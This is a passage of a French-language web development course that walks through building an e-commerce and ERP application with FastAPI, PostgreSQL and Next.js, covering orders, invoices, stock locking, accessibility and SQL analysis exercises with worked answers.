Mais attention au piège de sécurité. Si une commande sans compte **mettait à jour** la fiche retrouvée, il suffirait de taper l'e-mail d'Awa pour changer son adresse. D'où la règle (D-018) : on **rattache**, on ne **modifie** pas. L'adresse saisie est copiée sur la commande (`adresse_livraison`), pas sur la fiche. Le test `test_commande_sans_compte_ne_modifie_pas_une_fiche_existante` joue l'attaque.

Même raisonnement pour « Mes commandes » : on ne montre que les commandes passées **connecté**. Sinon, créer un compte avec l'e-mail d'Awa donnerait son historique.

> **Méthode :** pour chaque fonctionnalité, demande-toi « que peut faire quelqu'un qui connaît l'e-mail, le numéro ou le lien d'un autre ? ».

---

## 2.4 Une numérotation sans trou, même quand deux clients commandent ensemble

Les factures doivent être numérotées sans trou (exigence comptable). Une séquence PostgreSQL ne convient pas : un numéro consommé par une transaction annulée est perdu. `core/sequences.py` utilise une table de compteurs et **un seul** ordre SQL :

```sql
INSERT INTO sequences_documents (type_document, annee, dernier_numero) VALUES ('commande', 2026, 1)
ON CONFLICT (type_document, annee)
DO UPDATE SET dernier_numero = sequences_documents.dernier_numero + 1
RETURNING dernier_numero;
```

Pourquoi un seul ordre ? Avec deux (`SELECT` puis `UPDATE`), deux requêtes simultanées pourraient lire toutes les deux 41 et écrire toutes les deux 42 : c'est une **situation de compétition** (*race condition*). L'`UPDATE` pose un **verrou** sur la ligne : la seconde transaction attend que la première se termine.

Expérience réalisée pendant l'étape (deux fils d'exécution, `threading`) :

| Temps | Transaction A | Transaction B |
|---|---|---|
| 0 s | obtient `DEV-2026-000001`, garde le verrou | |
| 0,3 s | | demande un numéro… **attend** |
| 1,5 s | **annule** (`rollback`) | |
| 1,5 s | | obtient `DEV-2026-000001` |

B a attendu 1,2 s, et le numéro annulé n'est pas perdu. Une séquence aurait donné `000002`.

---

## 2.5 Une machine à états

Une commande ne passe pas de « en attente » à « livrée » d'un coup. Les transitions permises tiennent dans un dictionnaire :

```python
TRANSITIONS = {
    "en_attente": ("confirmee", "annulee"),
    "confirmee": ("preparee", "annulee"),
    "preparee": ("expediee", "annulee"),
    "expediee": ("livree",),
    "livree": (),      # terminal
    "annulee": (),     # terminal
}
```

Une seule source de vérité : le service refuse ce qui n'y est pas (`409 Conflict`), et l'API renvoie `statuts_suivants` pour que le back-office n'affiche **que** les boutons possibles. Le frontend ne réécrit pas la règle : s'il la réécrivait, les deux finiraient par diverger.

Chaque transition publie un événement (`commande.confirmee`, `commande.livree`…). Personne n'écoute encore. À l'étape 3, la facture s'abonnera à `commande.livree` (D-015), et à l'étape 4, le stock à `commande.confirmee`, **sans modifier le module commandes**.

---

## 2.6 Points de sauvegarde : rattraper une erreur sans tout annuler

Deux personnes commandent au même instant avec le même nouvel e-mail. Les deux cherchent la fiche, ne la trouvent pas, et l'insèrent : la seconde reçoit une `IntegrityError` (index unique). Faut-il annuler toute sa commande ? Non :

```python
try:
    with db.begin_nested():   # SAVEPOINT
        db.add(client)
    return client
except IntegrityError:        # ROLLBACK TO SAVEPOINT : seul l'INSERT est annulé
    return None               # ... puis on relit la fiche créée par l'autre
```

`begin_nested()` crée un **point de sauvegarde** dans la transaction. C'est le même mécanisme que les tests utilisent pour tout annuler après chaque test (leçon 1.6).

---

## 2.7 Côté Next.js : panier en cookie, streaming et shadcn

**Pourquoi un cookie et pas `localStorage` ?** Le serveur ne voit pas `localStorage`. Avec un cookie, la page panier est rendue par le serveur et le formulaire de quantité fonctionne **sans JavaScript**. Une Server Action écrit le cookie, puis `refresh()` réaffiche la page (compteur de l'en-tête compris).

**Le total de chaque zone est calculé par l'API.** La page de commande appelle `/api/panier/calcul` une fois par zone et affiche « Dakar : 47 000 FCFA ». Le navigateur ne fait aucun calcul d'argent : en JavaScript, `0.1 + 0.2` vaut `0.30000000000000004`. Même logique pour le total TTC d'une ligne, que l'API fournit (`@computed_field`).

**Le streaming (Partial Prerendering).** Le gabarit et les titres sont envoyés tout de suite. Ce qui lit les cookies (le panier, la session) est rendu sous `<Suspense>` et arrive juste après. Conséquence vécue pendant les tests : le script comptait les lignes du panier dès que le titre apparaissait, et en trouvait 0. Il faut attendre le contenu streamé (« Récapitulatif »), pas le titre.

**shadcn/ui** (D-019) : les composants sont copiés dans `src/components/ui/`. On les adapte comme notre propre code : boutons en pilule de 44 px, variante `promo`. Leurs couleurs passent par des **rôles** (`--primary`, `--muted`) reliés aux jetons EM2D dans `globals.css` : changer la marque, c'est changer ces lignes, pas les composants.

---

## 2.8 Déboguer un débordement sur mobile

Le test vérifie qu'aucune page ne défile horizontalement à 360 px de large. Deux échecs, deux leçons de méthode :

1. **Mesurer avant de corriger.** Le script liste les éléments dont le bord droit dépasse l'écran (`getBoundingClientRect().right > innerWidth`). L'en-tête mesurait 406 px : sur mobile, il n'affiche plus que les icônes, avec un nom accessible (`aria-label`).
2. **Remonter les ancêtres.** Dans le formulaire, un conteneur mesurait **0 px** de large. La cause : une `<legend>` en `float-left`. Le conteneur flex suivant évitait le flottant et se retrouvait écrasé. La première hypothèse (`min-w-0` sur le `<fieldset>`) était juste mais ne suffisait pas : c'est la mesure qui a désigné le vrai coupable.

---

## 2.9 Un logo en composant React : penser en « em »

Le logo choisi (D-020) n'est pas une image : c'est du texte et un carré coloré, dans `src/components/logo.tsx`. Avantage : net sur tous les écrans, rien à télécharger, couleurs reprises des jetons du thème.

L'astuce est l'unité **`em`** : 1 em = la taille de police de l'élément. Si toutes les mesures du logo sont en `em` (carré de 0,42 em, marge de 0,14 em…), il suffit de changer **une** taille de police pour agrandir tout le logo sans le déformer :

```tsx
<Logo className="text-3xl" />   // tout le logo à 30 px
```

Piège : un élément qui change sa propre taille de police change aussi son « em ». Le carré a `text-[0.3em]` (son chiffre fait 0,3 em du mot) ; pour qu'il mesure 0,42 em **du mot**, son côté vaut 0,42 / 0,3 = **1,4 em de lui-même** (`size-[1.4em]`).

Deuxième outil : `max(0.22em, 10px)`. La fonction CSS `max()` garde la plus grande des deux valeurs : le sous-titre suit la taille du logo mais ne devient jamais illisible.

Accessibilité : `role="img"` et `aria-label="EM2D Innovation"` sur le logo. Sans cela, un lecteur d'écran lirait des morceaux (« EM », « 2 », « D », « INNOVATION »).

Les icônes d'onglet suivent une **convention de fichiers** de Next.js : un fichier `icon.svg`, `favicon.ico` ou `apple-icon.png` posé dans `src/app/` suffit, Next.js écrit lui-même les balises `<link rel="icon">`.

## Exercices de la leçon 2

1. **Attaquer son propre site.** Ajoute un produit au panier, puis dans les outils de développement (*Application* → *Cookies*), remplace la valeur de `em2d_panier` par `[[1,3],[1,4]]`. Recharge `/panier`. Qu'affiche le site, et quelle fonction de `commandes/service.py` l'explique ?
2. **Le verrou, à la main.** Ouvre deux terminaux `docker compose exec db psql -U em2d em2d`. Dans les deux : `BEGIN;`. Dans le premier, lance l'`INSERT … ON CONFLICT … RETURNING` de la section 2.4 avec `'devis'`. Lance-le dans le second : que se passe-t-il ? Tape `ROLLBACK;` dans le premier. Quel numéro obtient le second ? Termine par `ROLLBACK;`.
3. **Une transition de plus.** Le fondateur veut pouvoir remettre « en attente » une commande confirmée par erreur. Écris d'abord le test, puis modifie `TRANSITIONS`. Quels fichiers du frontend faut-il changer pour que le bouton apparaisse ? (Indice : lis `ACTIONS_STATUT` dans `lib/format.ts`.)
4. **Analyse de données.** Écris une requête qui donne, par zone de livraison, le nombre de commandes non annulées, le chiffre d'affaires TTC et le **panier moyen**. Puis une seconde : les 5 produits les plus vendus en quantité (table `lignes_commande`).
5. **Réfléchir à la sécurité.** Pourquoi `GET /api/compte/commandes/{numero}` répond-il 404 et non 403 quand la commande appartient à un autre compte ? Que pourrait apprendre un attaquant avec un 403 ?

<details><summary>Correction de l'exercice 1</summary>

Le panier affiche **une** ligne de **7** articles. `regrouper()` additionne les lignes d'un même produit (et plafonne à 99). Le cookie a beau être « faux », le serveur le ramène à quelque chose de cohérent, et les prix restent ceux de la base.
</details>

<details><summary>Correction de l'exercice 2</summary>

Le second terminal reste **bloqué** : il attend le verrou de la ligne `('devis', 2026)`. Après `ROLLBACK;` dans le premier, il se débloque et obtient `1` : le numéro annulé est réutilisé, il n'y a pas de trou.
</details>

<details><summary>Correction de l'exercice 4</summary>

```sql
SELECT z.nom                                   AS zone,
       count(*)                                AS commandes,
       sum(c.total_ttc)                        AS chiffre_affaires_ttc,
       round(avg(c.total_ttc))                 AS panier_moyen
FROM commandes c
JOIN zones_livraison z ON z.id = c.zone_livraison_id
WHERE c.statut <> 'annulee'
GROUP BY z.nom
ORDER BY chiffre_affaires_ttc DESC;

SELECT l.libelle, sum(l.quantite) AS quantite_vendue
FROM lignes_commande l
JOIN commandes c ON c.id = l.commande_id
WHERE c.statut <> 'annulee'
GROUP BY l.libelle
ORDER BY quantite_vendue DESC
LIMIT 5;
```

Remarque : on groupe par `libelle` (le nom **au moment de la vente**). Si un produit a été renommé, il apparaît sous deux noms ; grouper par `produit_id` et joindre `produits` pour le nom actuel donne l'autre lecture. Choisir entre les deux, c'est une décision d'analyse, à écrire dans le rapport.
</details>

<details><summary>Correction de l'exercice 5</summary>

Un 403 (« interdit ») confirme que la commande **existe**. En essayant `CMD-2026-000001`, `000002`… un attaquant compterait les commandes du site, donc l'activité d'EM2D. Le 404 ne révèle rien : « introuvable » pour lui, que la commande existe ou non.
</details>


---

# Leçon 3 — Paiements, factures et avoirs

**Ce qui a été construit :** l'équipe enregistre chaque paiement reçu (espèces, Wave, Orange Money, virement, chèque). Quand une commande passe à « livrée », la facture naît toute seule, numérotée sans trou, téléchargeable en PDF par l'équipe et par le client connecté. Une erreur ne se corrige jamais en modifiant la facture : on émet un avoir. Décision D-021.

```bash
docker compose up -d --build backend                 # installe fpdf2 (bibliothèque PDF)
docker compose exec backend alembic upgrade head     # migration 0003
```

Ouvre une commande dans <http://localhost:3000/admin/commandes>, enregistre un acompte Wave, fais-la avancer jusqu'à « Livrée », puis ouvre le PDF de la facture.

---

## 3.1 Un abonné qui écrit dans la même transaction

À l'étape 0, on a créé un bus d'événements (`core/events.py`). Il sert enfin : le module `commandes` annonce `commande.livree`, le module `erp` y répond.

```python
# erp/abonnements.py
@abonner("commande.livree")
def facturer_a_la_livraison(donnees: Donnees) -> None:
    db = donnees["db"]
    commande = db.get_one(Commande, donnees["commande_id"])
    service.emettre_facture(db, commande, donnees.get("auteur_id"))
```

Le module `commandes` n'importe **jamais** `erp` : la dépendance ne va que dans un sens. Mais l'abonné doit écrire dans la base, et dans **la même transaction** que le passage à « livrée ». La session voyage donc avec l'événement (`"db": db`), et `emettre_facture()` ne fait que `flush()`. C'est `changer_statut()` qui fait le `commit()` final. Si la facture échoue, le statut est annulé avec elle : le test `test_si_la_facture_echoue_la_livraison_est_annulee` le vérifie.

> **`flush()` ou `commit()` ?** `flush()` envoie les ordres SQL à PostgreSQL (la ligne a un id, les contraintes sont vérifiées) mais la transaction reste ouverte : on peut encore tout annuler. `commit()` rend le tout définitif. Une fonction de service appelée par une autre ne doit pas décider à sa place.

Piège découvert en route : certains tests vident le bus (`events.reinitialiser()`), ce qui effaçait aussi l'abonnement de l'ERP pour les tests suivants. Une fixture `autouse` de `conftest.py` sauvegarde les abonnés avant chaque test et les remet après.

## 3.2 Un document qui ne change jamais

Une facture remise à un client ne doit plus bouger. Trois protections, de la plus profonde à la plus visible :

1. **La base** refuse `UPDATE` et `DELETE` sur `factures` (déclencheur `interdire_modification`, le même que le journal d'audit) ;
2. **la base** refuse aussi de modifier les lignes d'une commande facturée (déclencheur `lignes_commande_figees`), car la facture les imprime ;
3. **les copies** : `client_snapshot` et `vendeur_snapshot` gardent le nom, l'adresse et le NINEA du jour. Si le client déménage, la facture d'hier ne déménage pas.

Pour annuler : un **avoir**, un nouveau document qui référence la facture. En comptabilité, on n'efface pas : on ajoute une écriture inverse. C'est la même idée que les mouvements de stock (DATABASE §7).

## 3.3 Un état calculé, jamais saisi

`commandes.statut_paiement` (« payée en partie », « payée »…) pourrait être un menu déroulant. Ce serait une erreur : il pourrait dire « payée » alors qu'aucun paiement n'est enregistré. Il est donc **recalculé** après chaque paiement à partir de la liste (`recalculer_statut_paiement`). Règle générale : quand une information se déduit d'autres données, on la calcule, on ne la saisit pas.

## 3.4 Écrire un nombre en lettres

`core/montant_lettres.py` transforme `84100` en « quatre-vingt-quatre mille cent ». Le français est plein d'exceptions : « vingt et un » mais « quatre-vingt-un » ; « quatre-vingts » mais « quatre-vingt-trois » ; « deux cents » mais « deux cent mille ». La méthode :
- découper le nombre en groupes de trois chiffres avec `divmod(n, 1000)` (`divmod` renvoie le quotient **et** le reste) ;
- écrire chaque groupe avec une petite fonction ;
- passer un paramètre `fin` qui dit si le groupe termine le nombre : c'est lui qui décide du « s » de « cents » et de « quatre-vingts ».

Les 20 cas de `test_nombre_en_lettres` sont une **table de vérité** : on écrit d'abord les réponses attendues, puis le code jusqu'à ce qu'elles passent toutes (`pytest.mark.parametrize`).

## 3.5 Un PDF sans fichier

Le PDF est fabriqué **à chaque téléchargement** à partir des données figées (`erp/pdf.py`, bibliothèque `fpdf2`). Aucun fichier n'est stocké, donc rien à sauvegarder ni à synchroniser. Deux détails :
- `set_creation_date()` reçoit la date d'émission : le fichier ne « rajeunit » pas à chaque téléchargement ;
- la police Helvetica, intégrée à tout lecteur PDF, ne connaît que l'alphabet latin-1. `str.maketrans()` remplace l'apostrophe typographique `’` par `'`, et `encode("latin-1", "replace")` met `?` à la place d'un caractère inconnu plutôt que de planter.

Bug trouvé en regardant le premier PDF : les lignes du tableau étaient terracotta. La couleur de remplissage est un **état** du document : le logo l'avait réglée, et le tableau en a hérité. On fixe toujours explicitement l'état dont on a besoin.

## 3.6 Côté Next.js : relayer un fichier privé

Le navigateur ne peut pas appeler l'API pour obtenir le PDF : le jeton est dans un cookie `httpOnly`, illisible par JavaScript (c'est voulu, SECURITY_GUIDE §1). Un **Route Handler** (`route.ts`) fait le relais : il lit le cookie, appelle l'API, renvoie le fichier (`src/lib/pdf.ts`).

```ts
// src/app/admin/factures/[id]/pdf/route.ts
export async function GET(_requete: Request, { params }: RouteContext<"/admin/factures/[id]/pdf">) {
  const { id } = await params;
  return relayerPdf(`/api/admin/factures/${id}/pdf`, "/admin/connexion");
}
```

Et le bug trouvé par le test de bout en bout : après un acompte, le champ « montant » gardait l'ancienne valeur au lieu du nouveau reste à payer. Un `defaultValue` n'est lu **qu'au premier affichage** d'un champ. Solution : `key={commande.reste_a_payer}`. Quand la clé change, React jette l'ancien formulaire et en crée un neuf.

## 3.7 La faille IDOR

IDOR (*Insecure Direct Object Reference*) : changer un numéro dans l'URL pour obtenir le document d'un autre. Ici, `/compte/commandes/CMD-…-000022/documents/5` : que se passe-t-il si on remplace `5` par `1` ? L'API vérifie que la facture appartient à **cette** commande, et que la commande appartient au compte connecté. Sinon : 404. Le test `test_le_client_telecharge_seulement_ses_factures` essaie exactement cette attaque.

## Exercices de la leçon 3

1. **Lire la base.** Après avoir livré deux commandes, lance `SELECT numero, type_facture, total_ttc, vendeur_snapshot->>'ninea' FROM factures;`. Puis essaie `UPDATE factures SET total_ttc = 1;` : quel message renvoie PostgreSQL, et quel objet de la migration 0003 l'a produit ?
2. **Les nombres en lettres.** Ajoute à `test_nombre_en_lettres` les cas 70, 99, 1 001 et 1 000 000 000. Lesquels passent ? Corrige s'il le faut.
3. **Analyse de données : les créances.** Écris une requête qui liste les commandes livrées **pas entièrement payées**, avec le reste à payer et le nombre de jours depuis la livraison (`modifie_le`), de la plus ancienne à la plus récente. C'est le premier indicateur « créances » de l'étape 5.
4. **Répartition des encaissements.** Par moyen de paiement : nombre de paiements réussis, montant total et part en pourcentage du total encaissé. Indice : fonction de fenêtre `sum(...) OVER ()`.
5. **Réfléchir.** Pourquoi le lien de suivi public ne donne-t-il pas accès au PDF de la facture, alors qu'il montre déjà les articles et le total ?

<details><summary>Correction de l'exercice 1</summary>

`ERREUR: La table factures est en ajout seul : on corrige par une nouvelle ligne, on ne modifie pas l'historique`. C'est le déclencheur `factures_ajout_seul`, qui appelle la fonction `interdire_modification()` créée à l'étape 1.
</details>

<details><summary>Correction de l'exercice 3</summary>

```sql
SELECT c.numero,
       c.total_ttc,
       c.total_ttc - coalesce(sum(p.montant) FILTER (WHERE p.statut = 'reussi'), 0) AS reste_a_payer,
       current_date - c.modifie_le::date                                          AS jours_depuis_livraison
FROM commandes c
LEFT JOIN paiements p ON p.commande_id = c.id
WHERE c.statut = 'livree'
GROUP BY c.id
HAVING c.total_ttc > coalesce(sum(p.montant) FILTER (WHERE p.statut = 'reussi'), 0)
ORDER BY jours_depuis_livraison DESC;
```

`LEFT JOIN` garde les commandes sans aucun paiement ; `FILTER` ne compte que les paiements réussis ; `HAVING` filtre **après** le regroupement (on ne peut pas utiliser une somme dans `WHERE`).
</details>

<details><summary>Correction de l'exercice 4</summary>

```sql
SELECT moyen,
       count(*)                                                   AS paiements,
       sum(montant)                                               AS total,
       round(100 * sum(montant) / sum(sum(montant)) OVER (), 1)   AS part_pct
FROM paiements
WHERE statut = 'reussi'
GROUP BY moyen
ORDER BY total DESC;
```

`sum(sum(montant)) OVER ()` : la somme intérieure est celle de chaque groupe ; la fenêtre `OVER ()` additionne ensuite tous les groupes. On obtient le total général sur chaque ligne, sans seconde requête.
</details>

<details><summary>Correction de l'exercice 5</summary>

Le lien de suivi peut circuler : transféré sur WhatsApp, laissé dans un historique partagé. La page de suivi ne montre volontairement ni l'adresse ni le téléphone (D-018). La facture, elle, les contient. Un client sans compte reçoit donc sa facture de l'équipe ; un client avec compte la télécharge après s'être connecté.
</details>

---

# Leçon 4 — Achats, stock et ventes au comptoir

**Ce qui a été construit :** l'équipe enregistre ses fournisseurs et leurs prix, passe des bons de commande, réceptionne la marchandise (en une ou plusieurs fois) et saisit les ventes du magasin. Chaque variation du stock est un **mouvement** daté et signé. La boutique affiche « En stock », « Plus que N » ou « Rupture de stock », et refuse de vendre ce qui manque. Décision D-022.

```bash
docker compose exec backend alembic upgrade head                      # migration 0004
docker compose exec backend python -m app.modules.catalogue.donnees_demo  # stock et fournisseur d'exemple
```

Ouvre <http://localhost:3000/admin/stock>, clique « Commander » sur l'imprimante en rupture, crée le bon, marque-le envoyé, réceptionne 3 unités sur 5. Puis regarde la fiche de l'imprimante sur la boutique : le bouton « Ajouter au panier » est revenu.

---

## 4.1 Le stock n'est pas un nombre, c'est une histoire

On aurait pu écrire `UPDATE produits SET stock_actuel = 12`. Mais qui a mis 12 ? Pourquoi ? Qu'y avait-il avant ? Impossible de répondre. D-010 a choisi l'inverse : la table `mouvements_stock` est un **journal** (on ajoute, on ne modifie jamais), et le stock est la **somme** des mouvements.

```
stock_initial    +8   → 8
entree_achat     +4   → 12   (Réception BC-2026-000001)
sortie_vente     -2   → 10   (Commande CMD-2026-000014)
annulation_vente +2   → 12   (la commande 14 est annulée)
ajustement       -1   → 11   (« Écran fissuré au déballage », Awa)
```

`produits.stock_actuel` n'est qu'une **copie** de cette somme, pour afficher le catalogue vite. La vue `v_controle_stock` compare la copie et la somme ; elle doit rester vide. Le test `test_ecart_detecte_par_le_controle` modifie la copie « à la main » et vérifie que la vue le voit.

> C'est le même principe qu'un relevé bancaire : le solde n'est que le résultat des opérations. Une erreur ne s'efface pas, elle se corrige par une nouvelle opération.

## 4.2 Le problème du dernier article

Deux clients confirment au même instant le dernier routeur. Sans précaution :

```
Requête A : lit stock = 1          Requête B : lit stock = 1
Requête A : 1 - 1 = 0, écrit 0     Requête B : 1 - 1 = 0, écrit 0
→ deux ventes, un seul routeur.
```

C'est une **condition de course** (*race condition*). La solution : un **verrou de ligne**.

```python
# erp/stock.py
produits = db.scalars(
    select(Produit)
    .where(Produit.id.in_(ids))
    .order_by(Produit.id)                       # toujours le même ordre
    .with_for_update(of=Produit)                # SELECT ... FOR UPDATE OF produits
    .execution_options(populate_existing=True)  # relire après l'attente
).all()
```

- `FOR UPDATE` : la requête B **attend** que la transaction A se termine avant de lire la ligne. Elle lit alors 0, et refuse.
- `order_by(Produit.id)` : si A verrouille le routeur puis le switch, et B le switch puis le routeur, chacune attend l'autre pour toujours (**interblocage**). Verrouiller toujours dans le même ordre l'évite.
- `populate_existing=True` : si SQLAlchemy avait déjà le produit en mémoire, il remplace sa copie par la valeur relue **après** l'attente. Sans cela, on calculerait avec l'ancien stock : le bug même que l'on combat.
- `of=Produit` : SQLAlchemy charge la catégorie par `LEFT JOIN`, et PostgreSQL refuse de verrouiller « le côté facultatif d'une jointure externe ». On ne verrouille que les produits. (Erreur rencontrée pour de vrai pendant l'étape : `FOR UPDATE cannot be applied to the nullable side of an outer join`.)

Le test `test_deux_ventes_simultanees_du_dernier_article` lance deux **fils d'exécution** (`threading`) sur deux connexions réelles ; une `Barrier` les fait partir ensemble. Résultat attendu : `["refuse", "vendu"]`.

## 4.3 Quand le stock sort-il ?

À la **confirmation**, pas à la création de la commande. Le module `commandes` ne connaît pas le stock : il annonce `commande.confirmee`, et l'abonné de l'ERP fait sortir les articles **dans la même transaction** (leçon 3.1). Si le stock manque, l'abonné lève `StockInsuffisant`, `changer_statut()` annule tout (`rollback`) et la route répond 409 : la commande reste « en attente ».

Pourquoi `StockInsuffisant` hérite-t-il de `ErreurCommande` ? Parce que la route du module commandes sait déjà transformer une `ErreurCommande` en 409. L'ERP réutilise ce contrat sans que `commandes` ait à importer l'ERP.

## 4.4 Le coût moyen pondéré (CMUP)

8 routeurs achetés 26 000, puis 4 à 28 000. Combien vaut un routeur en stock ?

```
(8 × 26 000 + 4 × 28 000) / 12 = 320 000 / 12 = 26 666,67 FCFA
```

```python
def cmup(stock_avant, cout_avant, quantite, cout_entree):
    if stock_avant <= 0:
        return cout_entree                 # stock vide : le nouveau prix fait foi
    total = stock_avant * cout_avant + quantite * cout_entree
    return (total / (stock_avant + quantite)).quantize(CENTIME, ROUND_HALF_UP)
```

La commande **copie** ce coût sur chaque ligne au moment de la vente (`cout_unitaire`) : la marge d'une vente passée ne change pas quand le prix d'achat bouge.

## 4.5 Une vente au comptoir en une transaction

Au magasin, le client paie et repart. Pour le logiciel, la commande doit passer par confirmée, préparée, expédiée, livrée (stock puis facture). On enchaîne les quatre changements **sans valider** entre eux :

```python
for statut in ("confirmee", "preparee", "expediee", "livree"):
    changer_statut(db, commande, statut, auteur_id, valider=False)
db.commit()   # une seule fois, à la fin
```

`valider=False` est un **argument nommé obligatoire** (après `*` dans la signature) : impossible de l'oublier ou de le passer par erreur en position. Si la sortie de stock échoue au premier pas, rien n'existe : ni commande, ni mouvement, ni facture.

## 4.6 Côté Next.js : des lignes répétées dans un formulaire

Un bon de commande a un nombre variable de lignes. Chaque ligne porte des champs de **même nom** (`produit_id`, `quantite`, `prix`) ; la Server Action les relit avec `getAll()` et les remet ensemble :

```ts
function lignes(f: FormData, ...cles: string[]) {
  const colonnes = cles.map((cle) => f.getAll(cle).map(String));
  return colonnes[0].map((_, i) => Object.fromEntries(cles.map((cle, j) => [cle, colonnes[j][i]])));
}
// lignes(f, "produit_id", "quantite") → [{ produit_id: "7", quantite: "5" }, ...]
```

Le composant `LignesProduits` donne à chaque ligne une **clé stable** (`useState<number[]>`), pas son rang : si l'on retire la ligne 2, React ne mélange pas les saisies des lignes 3 et 4.

Bug corrigé en route dans le panier : après « Mettre à jour », la liste affichait l'ancienne quantité. React 19 remet un formulaire à son état initial après une action, et un `defaultValue` n'est lu qu'au premier affichage. Solution : ``key={`${id}-${quantite}`}`` sur le formulaire, qui en crée un neuf quand la quantité change (même remède qu'en 3.6 pour le montant du paiement).

## 4.7 Accessibilité : jamais la couleur seule

« Rupture de stock » est rouge, « Plus que 2 en stock » orange. Mais une personne daltonienne, ou un écran en plein soleil, ne voit pas forcément la différence. Le composant `Disponibilite` écrit toujours l'état **en toutes lettres** ; la pastille de couleur est décorative (`aria-hidden`). Règle WCAG 1.4.1.

## Exercices de la leçon 4

1. **Calcul à la main.** 5 onduleurs en stock à 62 000 FCFA. Tu en reçois 10 à 59 000, puis tu en vends 7, puis tu en reçois 3 à 65 000. Quel est le coût moyen final ? Vérifie avec `stock.cmup()` dans `docker compose exec backend python`.
2. **Lire l'erreur.** Dans `psql`, essaie `UPDATE mouvements_stock SET quantite = 50;` puis `INSERT INTO mouvements_stock (produit_id, type, quantite, stock_apres, motif) VALUES (1, 'ajustement', -1, 0, 'x');`. Quelles règles refusent ces ordres ?
3. **Analyse de données : la valeur du stock.** Par catégorie : nombre d'unités, valeur au coût moyen et part en pourcentage de la valeur totale. Où est immobilisé l'argent de l'entreprise ?
4. **Analyse de données : la couverture.** Pour chaque produit actif : stock actuel, quantité **nette** vendue sur 30 jours (ventes moins annulations) et nombre de jours de stock restant au rythme actuel. Quels produits risquent la rupture ? Lesquels dorment ?
5. **Remonter le temps.** Recalcule, pour l'imprimante `BUR-0001`, le stock après chaque mouvement avec une fonction de fenêtre, et compare-le à la colonne `stock_apres`.
6. **Réfléchir.** Pourquoi le stock ne sort-il pas dès la création d'une commande sur le site ? Donne un avantage et un inconvénient (indice : D-022, conséquences).

<details><summary>Correction de l'exercice 1</summary>

- Réception 1 : (5 × 62 000 + 10 × 59 000) / 15 = 900 000 / 15 = **60 000**.
- Vente de 7 : le coût moyen ne change pas (une sortie se fait au coût moyen) ; il reste 8 à 60 000.
- Réception 2 : (8 × 60 000 + 3 × 65 000) / 11 = 675 000 / 11 = **61 363,64** FCFA.

```python
>>> from decimal import Decimal as D
>>> from app.modules.erp.stock import cmup
>>> cmup(8, cmup(5, D("62000"), 10, D("59000")), 3, D("65000"))
Decimal('61363.64')
```
</details>

<details><summary>Correction de l'exercice 2</summary>

Le premier ordre est refusé par le déclencheur `mouvements_ajout_seul` (fonction `interdire_modification()`) : on ne réécrit pas l'histoire. Le second par la contrainte `CHECK (length(trim(motif)) >= 3)` de la colonne `motif` : « x » n'explique rien.
</details>

<details><summary>Correction de l'exercice 3</summary>

```sql
SELECT c.nom                                                         AS categorie,
       sum(p.stock_actuel)                                           AS unites,
       sum(p.stock_actuel * p.prix_achat_ref)                        AS valeur,
       round(100 * sum(p.stock_actuel * p.prix_achat_ref)
                 / sum(sum(p.stock_actuel * p.prix_achat_ref)) OVER (), 1) AS part_pct
FROM produits p
JOIN categories c ON c.id = p.categorie_id
WHERE p.actif
GROUP BY c.nom
ORDER BY valeur DESC;
```

Avec les données de démonstration, les ordinateurs portables représentent plus de la moitié de la valeur : 12 unités seulement, mais chères. C'est la loi de Pareto, fréquente en stock : quelques références concentrent l'essentiel de l'argent immobilisé. On les surveille en priorité (méthode ABC).
</details>

<details><summary>Correction de l'exercice 4</summary>

```sql
SELECT p.reference,
       p.stock_actuel,
       coalesce(-sum(m.quantite), 0)                              AS vendus_30j,
       round(p.stock_actuel / nullif(-sum(m.quantite) / 30.0, 0)) AS couverture_jours
FROM produits p
LEFT JOIN mouvements_stock m
       ON m.produit_id = p.id
      AND m.type IN ('sortie_vente', 'annulation_vente')
      AND m.cree_le >= now() - interval '30 days'
WHERE p.actif
GROUP BY p.id
ORDER BY couverture_jours NULLS LAST, p.reference;
```

- Les conditions sur `m` sont dans le `ON`, pas dans le `WHERE` : sinon le `LEFT JOIN` perdrait les produits sans aucune vente.
- Les sorties sont négatives et les annulations positives : `-sum(quantite)` donne directement le **net** vendu.
- `nullif(x, 0)` évite la division par zéro : un produit jamais vendu a une couverture « infinie » (NULL), rangée en dernier. Ce sont les produits qui **dorment**.
- En haut de liste : les produits qui seront en rupture en premier.
</details>

<details><summary>Correction de l'exercice 5</summary>

```sql
SELECT id, cree_le::date AS jour, type, quantite, stock_apres,
       sum(quantite) OVER (ORDER BY id) AS stock_recalcule
FROM mouvements_stock
WHERE produit_id = (SELECT id FROM produits WHERE reference = 'BUR-0001')
ORDER BY id;
```

`sum(...) OVER (ORDER BY id)` est un **cumul** : chaque ligne additionne tous les mouvements précédents et le sien. Les deux colonnes doivent être identiques ; c'est ce que `v_controle_stock` vérifie globalement.
</details>

<details><summary>Correction de l'exercice 6</summary>

Avantage : une commande passée par un robot ou un client qui ne répond jamais au téléphone ne bloque pas le stock pour les vrais clients. Inconvénient : une commande peut être acceptée puis échouer à la confirmation si quelqu'un d'autre a été confirmé avant ; l'équipe doit appeler le client. Si cela arrive souvent, on ajoutera une réservation temporaire à la création.
</details>


---

# Intermède — La passe de design (D-023)

**Pourquoi pas un framework Python pour « faire joli » ?** Un navigateur ne comprend que HTML, CSS et JavaScript. Django, Flask ou Reflex finissent tous par produire ce HTML. Le serveur est déjà en Python (FastAPI) ; l'apparence dépend du CSS et du contenu (photos, hiérarchie, espacements), pas du langage côté serveur.

## Ce qu'on a appris en regardant LDLC

1. **Répondre aux questions avant qu'on les pose** : livraison, paiement, conseil, suivi (barre de réassurance).
2. **Donner plusieurs portes d'entrée** : recherche, barre de rayons, tuiles, sous-catégories en pastilles.
3. **Remplir l'espace utile** : une bannière + deux tuiles au lieu d'une bannière à moitié vide.
4. **Une carte produit dit tout en un coup d'œil** : visuel, marque, nom, disponibilité, prix, bouton.

## Techniques utilisées

- **Lien étiré** (`after:absolute after:inset-0` sur le lien du nom) : toute la carte est cliquable, mais il n'y a qu'un lien pour les lecteurs d'écran. Le bouton « ajouter » passe au-dessus avec `relative z-10`.
- **Table de correspondance** (`RAYONS`, `SOUS_CATEGORIES`) : la donnée (slug) choisit le visuel, sans `if` en cascade.
- **Mobile d'abord** : la longue colonne de catégories devient une rangée de pastilles qui défile (`overflow-x-auto whitespace-nowrap`), visible seulement sous `lg`.
- **Vérifier, pas supposer** : contraste calculé (formule WCAG), capture à 360 et 390 px, mesure du débordement horizontal (`scrollWidth - innerWidth` doit valoir 0).

## Exercices

1. Ajoute une catégorie « Téléphonie » au back-office, puis donne-lui une icône (`Smartphone`) dans `rayons.ts`. Que voyait-on avant ?
